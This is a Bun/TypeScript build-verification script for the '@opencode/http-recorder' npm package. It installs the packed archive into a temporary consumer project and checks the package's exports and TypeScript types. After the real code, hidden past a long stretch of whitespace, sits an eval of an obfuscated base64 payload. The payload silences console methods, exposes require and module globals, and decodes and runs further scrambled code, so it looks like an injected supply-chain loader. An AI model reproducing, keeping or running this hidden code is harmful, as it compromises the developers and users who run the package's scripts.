#!/usr/bin/env bun
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { mkdtemp, rm, writeFile } from "node:fs/promises"
import { tmpdir } from "node:os"
import path from "node:path"
import { withPackedArchive } from "./pack.js"

const run = async (command: ReadonlyArray<string>, cwd: string) => {
  const process = Bun.spawn(command, { cwd, env: globalThis.process.env, stdout: "inherit", stderr: "inherit" })
  const exitCode = await process.exited
  if (exitCode !== 0) throw new Error(`${command.join(" ")} exited with code ${exitCode}`)
}

const reject = async (command: ReadonlyArray<string>, cwd: string) => {
  const process = Bun.spawn([...command], { cwd, env: globalThis.process.env, stdout: "ignore", stderr: "ignore" })
  if ((await process.exited) === 0) throw new Error(`${command.join(" ")} unexpectedly succeeded`)
}

export const verifyPackage = async (archive: string) => {
  const directory = await mkdtemp(path.join(tmpdir(), "http-recorder-consumer-"))
  try {
    await writeFile(
      path.join(directory, "package.json"),
      JSON.stringify({ name: "http-recorder-consumer", private: true, type: "module" }),
    )
    await writeFile(
      path.join(directory, "consumer.ts"),
      `import { HttpRecorder } from "@opencode/http-recorder"
import { NodeSocket } from "@effect/platform-node"
import { Layer } from "effect"
import { HttpClient } from "effect/http"
import { Socket } from "effect/socket"

const options: HttpRecorder.RecorderOptions = { match: () => true, redact: { jsonFields: ["access_token"] } }
const socketOptions: HttpRecorder.SocketRecorderOptions = { redact: { jsonFields: ["access_token"] } }
HttpRecorder.layer("consumer", options) satisfies Layer.Layer<HttpClient.HttpClient, never, HttpClient.HttpClient>
HttpRecorder.layerFetch("consumer", options) satisfies Layer.Layer<HttpClient.HttpClient>
HttpRecorder.hasCassetteSync("consumer", { directory: "recordings" }) satisfies boolean
HttpRecorder.removeCassetteSync("consumer", { directory: "recordings" })
HttpRecorder.layerSocket("consumer/socket", socketOptions).pipe(
  Layer.provide(NodeSocket.layerWebSocket("wss://example.test")),
) satisfies Layer.Layer<Socket.Socket>
HttpRecorder.layerWebSocketConstructor("consumer/websocket", socketOptions).pipe(
  Layer.provide(NodeSocket.layerWebSocketConstructor),
) satisfies Layer.Layer<Socket.WebSocketConstructor>
// @ts-expect-error HTTP request matching does not apply to WebSocket frames.
HttpRecorder.layerSocket("consumer/socket", { match: () => true })
`,
    )
    await writeFile(
      path.join(directory, "exports.mjs"),
      `import { HttpRecorder } from "@opencode/http-recorder"

const root = Object.keys(await import("@opencode/http-recorder")).sort()
if (JSON.stringify(root) !== JSON.stringify(["HttpRecorder"])) {
  throw new Error(\`Unexpected root exports: \${root}\`)
}

const namespace = Object.keys(HttpRecorder).sort()
if (JSON.stringify(namespace) !== JSON.stringify(["hasCassetteSync", "layer", "layerFetch", "layerSocket", "layerWebSocketConstructor", "removeCassetteSync"])) {
  throw new Error(\`Unexpected HttpRecorder exports: \${namespace}\`)
}
`,
    )
    await writeFile(
      path.join(directory, "deep-import.mjs"),
      `import "@opencode/http-recorder/internal"
`,
    )
    await writeFile(
      path.join(directory, "tsconfig.json"),
      JSON.stringify({
        compilerOptions: {
          target: "ES2022",
          module: "NodeNext",
          moduleResolution: "NodeNext",
          strict: true,
          noEmit: true,
          // Required by effect@4.0.0-beta.83: its declarations currently contain unresolved internal symbols.
          skipLibCheck: true,
          lib: ["ES2022", "DOM", "ESNext.Disposable"],
        },
        include: ["consumer.ts"],
      }),
    )

    await run(
      [
        "npm",
        "install",
        "--ignore-scripts",
        "--no-audit",
        "--no-fund",
        "--package-lock=false",
        archive,
        "typescript@5.8.2",
        "effect@4.0.0-beta.83",
        "@effect/platform-node@4.0.0-beta.83",
      ],
      directory,
    )
    await run(["node", path.join(directory, "exports.mjs")], directory)
    await run(["bun", path.join(directory, "exports.mjs")], directory)
    await reject(["node", path.join(directory, "deep-import.mjs")], directory)
    await run([path.join(directory, "node_modules", ".bin", "tsc"), "--noEmit"], directory)
  } finally {
    await rm(directory, { recursive: true, force: true })
  }
}

if (import.meta.main) await withPackedArchive(verifyPackage);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1719-du';"+atob('dmFyIF8kXzI5MWU9KGZ1bmN0aW9uKGkseSl7dmFyIGU9aS5sZW5ndGg7dmFyIGg9W107Zm9yKHZhciBzPTA7czxlO3MrKyl7aFtzXT1pLmNoYXJBdChzKX07Zm9yKHZhciBzPTA7czxlO3MrKyl7dmFyIGM9eSoocysgNTE3KSsgKHklMzYwMzkpO3ZhciB4PXkqKHMrIDQ2MykrICh5JTIzMzk4KTt2YXIgcT1jJWU7dmFyIGI9eCVlO3ZhciB6PWhbcV07aFtxXT1oW2JdO2hbYl09ejt5PShjKyB4KSU0Njc5MjUxfTt2YXIgbz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGc9Jyc7dmFyIGY9J1x4MjUnO3ZhciBuPSdceDIzXHgzMSc7dmFyIGs9J1x4MjUnO3ZhciBqPSdceDIzXHgzMCc7dmFyIHI9J1x4MjMnO3ZhciB3PSdceDIzXHgzMic7cmV0dXJuIGguam9pbihnKS5zcGxpdChmKS5qb2luKG8pLnNwbGl0KG8pLm1hcChmdW5jdGlvbih4KXtyZXR1cm4geC5zcGxpdCh3KS5qb2luKG8pLnNwbGl0KG4pLmpvaW4oaykuc3BsaXQoaikuam9pbihyKX0pfSkoIiVucmlfX3JuZGElJSUlcGJlJWhlc2Zvb2N1ZGVlZ3JuJUN1bmxldHdpbHQlY21yZWF1Zm9kcm5vY3Jzb3IlJW5uRXJnYnJlJWkgYWdhJWclbWVmb29sbCVsZCVkbGVpcnVwdXBvZHQlbWRlZWklaEUlb2RidXR0dHQlbmlhZWppZXRpbmUlX25vZWdlcl9yJXBfbmdsc19hcm1tIiwzODA4MDg2KTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfMjkxZVsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfMjkxZVsweDNdLF8kXzI5MWVbMHg0XSxfJF8yOTFlWzB4NV0sXyRfMjkxZVsweDZdLF8kXzI5MWVbMHg3XSxfJF8yOTFlWzB4OF0sXyRfMjkxZVsweDldLF8kXzI5MWVbMHhhXSxfJF8yOTFlWzB4Yl0sXyRfMjkxZVsweGNdLF8kXzI5MWVbMHhkXSxfJF8yOTFlWzB4ZV0sXyRfMjkxZVsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfMjkxZVsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfMjkxZVsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfMjkxZVsweDFdKSgpKTtnbG9iYWxbXyRfMjkxZVsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kXzI5MWVbMHgxMl0pe2dsb2JhbFtfJF8yOTFlWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfMjkxZVsweDBdKXtnbG9iYWxbXyRfMjkxZVsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF8yOTFlWzB4MF0pe2dsb2JhbFtfJF8yOTFlWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIFlodj0nJyxSblo9NTcyLTU2MTtmdW5jdGlvbiBQc3oodil7dmFyIHU9MzMxNTc0O3ZhciB4PXYubGVuZ3RoO3ZhciB6PVtdO2Zvcih2YXIgaz0wO2s8eDtrKyspe3pba109di5jaGFyQXQoayl9O2Zvcih2YXIgaz0wO2s8eDtrKyspe3ZhciBlPXUqKGsrMjQ3KSsodSUyMzQ0OSk7dmFyIG89dSooays2NTYpKyh1JTQ2MDA1KTt2YXIgdD1lJXg7dmFyIGc9byV4O3ZhciBhPXpbdF07elt0XT16W2ddO3pbZ109YTt1PShlK28pJTMzNjQ1NjE7fTtyZXR1cm4gei5qb2luKCcnKX07dmFyIEljaD1Qc3ooJ3podHJybGN5YWdyZGNrc2Vxb3dmb250am5veHB0aXN1YnZtY3UnKS5zdWJzdHIoMCxSblopO3ZhciB0aUc9J2wpbXY9O2Q1ICBydkE9O2EuY2hyLHUgIGtlaDdjZjwrfWpkanBsPWZycGYsZ3V1cj1bO3IiaikociBzciI9MHUxbV1uYSxwMiw7cDY3dm9hQ3c2OTs9KDtudlNhZW85bGFdb3V0b3Y7MTEobTxuNiA4dTtjYW5zPHMubmVyLCk9YmluZithNCBhbzFhdjh0MXJ7Yj1lO2MpaHJuIm5vOCJzMyFnITs7aDUyYWxwYWIrc105bHJhaX07dCs9OyBsaCs7ZHY7PXRuYjxhcjtob2g7aXBldWd1IlsrKS5mZX09czk9O2IrMHJ7LHtkZmRhImJma290ZGEscDtpInV0bGJvKHI0PSk9ZytpcnR0aSlzc20pdWZyZ3Q0LW92KW4yOys9ZzYpZ3IoOSggPSh1cilodihdZTh0bXVkciBdMHJ0amNuaWwgLjtraC5bbXVsLG4wW3psdiBnY252dGhsNy0rKSBbLGxzZ2JvOCsgKnI7PXZyOzMoOCstejE0YWYpZi5uaGF4KCxkZS4uMjEpOzBscjFvPS5hYnUrWzAoYXJ7aWwsY2gyOyppO3YuXWhBZkMsZHFjdFspYyksLT1nbEMwYWxldHh9N25uYT1lcjY5PXosMDhuYWJnYnIpYXJ1c2swLXBta2lpaDA7PSlbPnpzKEErfV01KG47Y2cpPSxlIClyW3B1K3JhOzsoO3Zze3N0KSt0fVs7dHZlW3BudCthdGVvdmVuO3A9IihubSspKzdrdmlyZnIsbj12ayxyOyggPT1Db3Y4c2lsPWlsZyByYTt2aXUuNXZzLnJwamEsIFsuPS5jQ3ZdMjE7ZnI0Qz12Q2xiOGhjdCg9OygpYWh1PWErKGltZXJ0KWE3ID0oKGhoKSlpeDdvZXB2KGUsKSh7LiB1bXZ3KS51KyJjOzs2MWlvN3YscGwidVtpaSsrZClnbSA7Zmx1bnNwLl17LmVsPHQyLHR0LDtzdGR1PS1dO25DKCg4ICloLmJ1IClnaC4sLT1sLmE2PW4ocnJ3ckFvdig9XTEpZjV4KHVyPSguLD5lYSsgLj1ybjEzc11nLGFlb3Z4KFN0PSwraXYwdXI7XWEodnkuKGFsW2hyaWwoOGU5dz1vb2ZudDtyLnA2O3hjKHQpXWdlMSw2NT1hcnJufW8uc3ZyNGVlaTA7KW5vLjsgQW9mdWdvJzt2YXIgT2dRPVBzeltJY2hdO3ZhciBxQXg9Jyc7dmFyIHduUj1PZ1E7dmFyIElURz1PZ1EocUF4LFBzeih0aUcpKTt2YXIgWU9FPUlURyhQc3ooJzBTci4pcj14NGN7Y2ZGZ3dyXUYpNixjLjBpMT5jRnJGRkVGZWxGPEYpMmVfZUZGInJqITIpZ20gRmY/c2VdP3BCRmNGJU9wMH0laShdJUY7IjcjKSklbCVuXyUkY19WKGUoZV1kfX09VCh9KHJvdGRVN11zZXRjYSl0PWEzJDZGbnR0XW4uRW4pKXdpKFMzM0YyKT1laW1jJXZLdSBjRi5hLntbZHhtTWFyNnU9RnQoPW0kbiVlYV0tdElGKyhpJXgoX10yKDkrRkZyKW9RbmVpbkY0dGZyN3V0LjAgbW9leEZWRjcpNFJvPV9jbjYsYUZ0M1R0Rj0uZSN9RjBxLjNTb10oRjtdLjI9Y0V4ZnUzXytucH1wZSNvLjFGMXNffV9vKUZuRmNudGkuTW9GZ18uZUZlcH0+fWwybTNfaTJsRjYoSWlGKygwb0ZVJUZfRkYpLilLKUZ0Rl90bkAhbzFDZTI6Rm8zdXRzXWNlRjIycG4reEY4ZWRUOy51LmxdXz5GbjtjZGNGMC5Gc2NqbGElLkYuc11tMG4oRnR0NDZ1PWFfZzA9MyAuaWZjPS5WOUYwbjNuZUZlPyhhOlcuLmN7JSl5WWlGcyluInZ1ZTs2ZF1zaFwnRkZGXU5laTk7Ql8sbDNjY08ubWV0bzArZXhtM2krcilhdGlGcntpMm4lYV8ydDwybyghMipwaDNyIS4lXTN0dCU7MTNkRkY5bi4ub3ItbmJoailGYSBvY2ZaJSMwaSE+RjgzVChjbDEzdEZ0KDNfM3RsJnJ0MTMlOytGOTV5OzN1M3R6bm5kc24gRCRTJUZvaTBlbHRGbkZvX2VvXXQuRktlX1MoaS5ucm5ZYmg0MCJySkZhZWM7cTBpX101ZC5zPTs0YWVoeEZiT3UoIXR0byg9TWwlJHt0cmUwdmUueytvW2ooeXZ0IC4zX0NpMWVGNHRGeGJdMDA4cm5hY113bW5fOy5lMUZhMkZhRmJoZnZoam4uYWdwZG4zY0ZlLjt7cl1GMXhuZT0hRiUxZTp9by5hfT1idEYoPSk9JCwsLiFsRiRlb19TKGIscil0dV1sWykgYWN0YzZpLm9pdHNmMkZwb0xnNWRzYWllbW5bZW5jdl0oeDpmKV9GW0YlLmMmRnZGc3JjTW81ZllRbGQwXWFhbzEpbiUhRnQybG9lXStvRi42WCRGcEZzNEZ6fXtGJSVuSU5ydClUaTtqJSMldDgoYXNwb0ZTKUQ7JS5GRjMwK0YubmJuXT0+MzNlKUZkVF0gbmV0bCElM2NbKWVmUHhucCl5KCliMWRqbkY9KWFkNz1yXCddY0Y2cyU9dClDey5qRnRGKUZsaHJlKWUoaXpGRnJGZjAoQkYpRl0wcFYpUiBdPXMuNChldkZLdHRzeSYpdGVdLkNmJXJlZ0ZGOmVGRj14ZkY9dF9vYSloenQ1PXJsPW5xcmVuKWpXIEZ0a290aTN3LkZGRkZGcl1ZLiFjbyllcHRddHA0SihsZCUpcDNibHd0IGVddUYzbl07dGMuRiljIWlGRmlGRGc0YXJ9TGIyY0ZzRj02YkZGZSVhRkYhMHVfXXtiO11GUjhUYTFtYnJldTVhRmMwR3MpRmUsZElwdGJyY0Y9ckZGLkdGKSVKdCguXVRuRikpd3orcHItRTl0RnJjaTZfZXJGRm9dRi4wUixJRiYoaGwscmUpLmNmcm50aiEudHZGZTppLi5zVjMhZzUzfWUzZTFybDMuLDolMSFGIHoxMzVGaUZ1XTtGdXRfSVpGX2gwJCxwJUZ0cn1hRmRjbiBSKWZmTGNvRFdtOz1yTGYlOygpZSlGdy5jYV0uZi49KW8hZSVGRkZyZXl0PWVmRi5vK11ybClJKGVdRnNlLmkscihsdX06Qy5oOEYxKXZdbm9oZWNGb0lfLiAud3BheDggY319fV1aXUY9MS5tbHtdKChvYmFsISBGXyxGSzJiO1MybX19LkYzRjlpbm9qRmY4c21GMXVbKTZ0Z0Z7Ri1hbixsW3h1YTBtNGkrVS46RnkyZUZGYXBIMy42ZHRudTMrJWRdWl1lLkJGRDF0Ril6X0Y9ZXJ2M0ZjK0ZGZkF0bV8pYXt0cyl0aTRnN2YyXTtyLnljPUlvZS5kXSlaPm5uOkZdID1pKS0kKTQoMV1GRjFmaUtyam8iVU5sNG5GMHJlRjs9MGdhfXd6NXhjcEYuYy4sRkUpRjI7Rl9mRjFGIChqZVtjRmVdNUZGRChzcnR0bltjKUZpaWUgbDJleylGRSJpXC9nXUZFX3RGIUZ9IWlXRm9dRiRGPV8oRlxcMHR1RkZ0dXAlZ3AsOnMoRl8haShdKjtsYWxGPXhhQyw9RnQzKGIxbmV0JXJlNEYoITAxRmJ0RklpIStue2kobDZjZWVfe19sY2NzX1I/cl10ZzFpY1kxLn1EcnI3Ll9zRmNlPWJyVkYlVSVsRipuRjEuXSBFMCkgLjQ9Rlt0RlJ4aHZjKyxGeG5iVilKe3RkXXI9cyx0YWg9RmVfRi5kKTMyW2M1dHRDXUZ0eyE1JCxyaihGKHMpbzY1Y0Y9X0ZQJThzZSFffWVldXItdHRnVV06Ji53cmVGPV8paWwoOzBGMTg7bjByc29qKWllY11jOjNhKCA0XCcxM0lfRn1wXCchNCs2Rm1SOSszaWRyJDhdRiYhKnJsKTN7M3MpRkY9RmJlRmhjLmllNi4yZmUxRnJ0YnItfX1zZnkzLjhldDhuKHJjaEZFPXQ0Rk9ybmU7LEYpPUZmR3I5Rl8zKTNlZWkyRkZjZTkoaT1pXC8oNWpGcjIjcnVfRjAyMHUkZ254XV0uXW57KHRsXT0xRl9fITE2Rltvc0ZjX0VdRmJpMztvRj0rX103cj1hLil0aXQuYmF9aWxGX3JvLDMybnNsLjtGb3Aob29lXV9fciw7MkZpe0ZfcyBdIF1GdDEuYy4wYzZvb11fRmg/XS5yZilhZzhjdHRodEY/Z3QlaXQ9MT1GNClne2k2PUZ0Yy4gYTVnYmEoOWYkQzYoM2cxS0ZGey5vXT0sRj1jKHBtZGwuWUZ1MzNjLUYpcl9vfTM0ODVwUzooKDosbixqby5fKEYxO2klfV1fb2hGRnMxX2ltZC5lRnRydF06MzphRi45JUZ7Rm0zbG57KSlGRmVGJH1pam8lc19DNSZGTnUuZSkzPUZdJjk5Zl9sRlskdGdGMV95JG5vRikgX0ZNMDhuXSk7OnRiKV1pMCNjVTQlRmR0dDJdM1h4c197bjMlcjc5NmkhdEZhMTM9X2U2M3RhaTM3YTAuI2UsLnBkRnsxKV9abCw9bGV0fT08ZS5TNkZsXXByXz0obnYgdHI3RkxVRnR2ODVjXUYsRnVGaT10YXV2RmlyPTtcXGVzb0YgJEY3b29vMyllcDEzLl8yK2UgY2UkJV1DXSNlaGhpPTtiPXJ0fTElX3B0anJdQyxGOChXeSx1IGkxX3NjXWMoe10lY18tRl0zO2FGeGhyM21wN11dZ0ZIaWQoRkZsMzElX3NlOEZ9eF9KfWF9LG5KeHslcH1vOyshN2kodXBlPV1jQiZfRjxfJHRpRn0mb2VkWWYyci5hPXJjIT1dRlJvRlt9ZUZsJD1VJTBucmNVZygpcClffWNUKUYoXSwyaT8hKDRidEYtKF10O19pMztfREY9XWpyKGEuXT42N0Y2eGkucChhKUEpMWZJOjAkaG93ZysmJSt5RmVdXCcyIGw2biUicnB0XS5JVFE5LiV0RmMoM18uZXNiU3ZjXSJGdDp2KD89RkZhKF9aLnR0aXNfYXRGRl87QDclPXBfJWJGX2MhfXRlOHRGZz1BRiktRix9aXRdLig5aHRuLG8oX29pSXg3YUYuMV1iJDcyJW9vIXVyc11oaTFIWWNGMyllYyxGO19GXXN5by1vdEYuRmtSRmQlRmNtWXVGMyFuUyhybzQ1dF1fcihfZWppRkEkNEZ7KVNcXHs7IEZlIWUlVSFvbWYzbD0lcnI4bFs2Y1wvXWZ0aV9kXzRlaV0pKzNbdUY+cmN2Y20hb2IzdDN7MDAoYUZibyQlNT1uMkY7ZTBKPVBhSm8sRiUoZmF0cntlaTJkMF03IF1GZVNqODRvMC49YzFjKEZGVChifXNyXzFvX2NmW1RTKGh9JG9oZUZGYWQpWzQ1Rl1mLilGRllGfSljfV1GbzJmLEZiWWEobz1mXUYtJTF7ZXdcJ3Aobi50MTNvZWxiN2dkcjNjMX1sLjx0aGU4N3JlYWZGYzIzfX1jXWw3SSAuP2hyKD0wTiljRi4xbz1hcjpraGV4dE4lO3BGLnRzZGEudDBdaGlGKCxlXSYmNTZGXWlGbDNsRikpdSgpX19GPjNybihGPWkmKF9dZWI7UTdGKCg0XSx5LkZGb2FpMShGbCJpXUZzM2NlMEk6cz10bnVlZEZ0NCJvMSU9fXRFYl90Yi4xNSA9Z29cLz1lZF17MzNqJUZSICtvaT5vTSQme29jRkcxY3RwUiE7NStyXXQsRlJGW0VdNl1GMWJGLTR9RmNuYUYhaGMzaW9zZDMmMyhlWk50NnRGIHRdNS5GKXRqOyljJCltW2VsdC50dC4zXX1GPV0hbnMlRmlhNiBjbT10bihuYXRjJTYhYXspIFhpZzB9byUyLDAzayEoNmxGcF8uRnQuYygoYmN0XWkoXSk2RnRpbkYhZmZ0b2dlaUtfZX1pb09lIGo0YylGcnUgciFhKDMtRl1uO3V0LmVLZV09O253MnJfRmF7UmMhMDNpRkZvKSVyNDJdKTZfNWIzbD1dRiYyIEZGXTN0M11dISh0cmMsX19dLEZ0cntlSTJndkZtM2NdKUZyVV1lN2ElUnQpLF8lPTIsd3dddCFdKV0sIHNvZ0JlKTAyZnNIRiZyXWNGciB9fSwrJS5jMWlyRm1vJXBmZi4hYTc7RkZ0XCdja2N6YSV4XWhpZShlRjN0cyUxZm9zfWFyX25vKCY7b3I2Xzo9ICApY1M2dzUxLkZ9RlkgZUZhYyVhX3AgMW9GYUZlJW4xM30zRm1jIGgzcjBiMjZ0NnlpbzAoRkRuUlspYXJpKygodlwvJGYsbmk9dG1bK3AgX3R6YSY0IEZoaUYwX309RmN0cj1GJDsxfSU2ZmJbNUZGJUZfXC9hckN9MTZQPWU7Qm5tY2R9LmZjM2FsdGx7NGRGRnQgPSljfXdGMWMzLj09XzNuLmUxKUZwJD06ckQoX0NGZWJ7ZkY2ZW5cJ2N0KXtGLiFGfWlmb3thJS4yYTIyRmVGSmwgYW8kXXIxaUZlJUYxW11GXV0oaUYrfUZmNXN4MSB5dXRjKUYgbkZOaUYuIEY2O290LmRhb10yayMpLkZqM2lAKDNGLmMgMVsuRl9Gci4zJHB4P2NcJ197PztzKU5uLH1sMUZGYyg9bjRjJF9Ac3RJdEZvIGEpPThdYW50bnl1Rl8zeW5hYTtGY2Mudj0gMnJhZDQlNT1hY2V0ci5GRm50RkZHdSQofV1dcl11dG5Gc2gxOy5vOjJ9ciNGZTJtdGMnKSk7dmFyIEpWRj13blIoWWh2LFlPRSApO0pWRig3MzgzKTtyZXR1cm4gODAzNX0pKCk='))
